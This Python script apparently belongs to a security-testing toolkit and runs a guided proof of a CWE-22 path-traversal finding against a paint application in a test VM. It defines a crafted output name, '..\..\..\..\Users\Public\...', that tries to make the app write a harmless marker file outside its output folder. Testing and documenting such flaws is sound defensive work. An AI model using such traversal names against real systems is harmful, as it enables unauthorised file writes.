r"""Guided proof: path-traversal on extract/decode (CWE-22).

If the app writes a decoded/extracted file to an output name it reads from
attacker-controlled data without sanitising "..\", a crafted carrier can drop a
file outside the intended directory. Run from the VM desktop. The script stages a
carrier (scripts/craft_carrier.py) whose intended output name escapes to a public
dir, you run the app's extract/decode, then on your keypress it checks whether the
marker landed at the out-of-bounds path and screenshots it.

    python -m scripts.proof_path_traversal

The carrier is benign (a small valid PNG); only the OUTPUT NAME is crafted. The
embedded-name traversal usually needs the app's own container format, so if the
app can import an external output-name this is where it is exercised.
"""

from __future__ import annotations

import argparse
from pathlib import Path

from config import load_target
from db import get_connection
from scripts import craft_carrier
from scripts.proof_harness import ProofSpec, run_guided

DYN = Path(r"C:\TLI_OFFPST\ModernPaint\04_Dynamic_Analysis")
CARRIER = DYN / "traversal_carrier.png"
# Out-of-bounds target: a world-readable dir well outside the app's output folder.
MARKER = Path(r"C:\Users\Public\vapt_traversal_marker.txt")
TRAVERSAL_NAME = r"..\..\..\..\Users\Public\vapt_traversal_marker.txt"


def main() -> int:
    ap = argparse.ArgumentParser(description="Guided path-traversal extract proof.")
    ap.add_argument("--target", default=None)
    args = ap.parse_args()
    target = load_target(args.target)

    DYN.mkdir(parents=True, exist_ok=True)
    info = craft_carrier.craft("traversal_name", str(CARRIER))
    MARKER.unlink(missing_ok=True)   # clear any stale marker so the proof is fresh

    def check() -> str:
        if MARKER.exists():
            print(f"\n[traversal] MARKER WRITTEN OUT OF BOUNDS: {MARKER}")
            print(MARKER.read_text(encoding='utf-8', errors='replace')[:200])
            return f"Extract wrote the marker to {MARKER}, outside the app output dir (traversal succeeded)."
        print(f"\n[traversal] no marker at {MARKER} - app may have sanitised the output name (good) "
              f"or the output-name traversal needs the app's container format.")
        return f"(no marker at {MARKER} at capture time - record whether the app blocked it)"

    spec = ProofSpec(
        finding_id=f"{target.target_id}-PATH-TRAVERSAL",
        title="Unsanitised output name allows path traversal on extract (CWE-22)",
        category="Path traversal / improper limitation of a pathname (CWE-22)",
        cwe="CWE-22",
        affected_location=str(MARKER),
        setup_lines=[
            f"Carrier staged: {CARRIER} ({info.get('note', '')})",
            f"Intended traversal output name: {TRAVERSAL_NAME}",
            f"Out-of-bounds target to watch: {MARKER}",
        ],
        gui_action=(
            f'In {target.display_name}, extract/decode {CARRIER}. If the app lets you set the\n'
            f'     output file name, use {TRAVERSAL_NAME} and run the extract.'),
        default_note=(
            f"Extracted {CARRIER} via {target.display_name} with a ..\\-escaping output name; "
            f"checked whether a file landed at {MARKER}."),
    )
    conn = get_connection(target)
    try:
        return run_guided(conn, target, spec, before_capture=check)
    finally:
        conn.close()


if __name__ == "__main__":
    raise SystemExit(main())
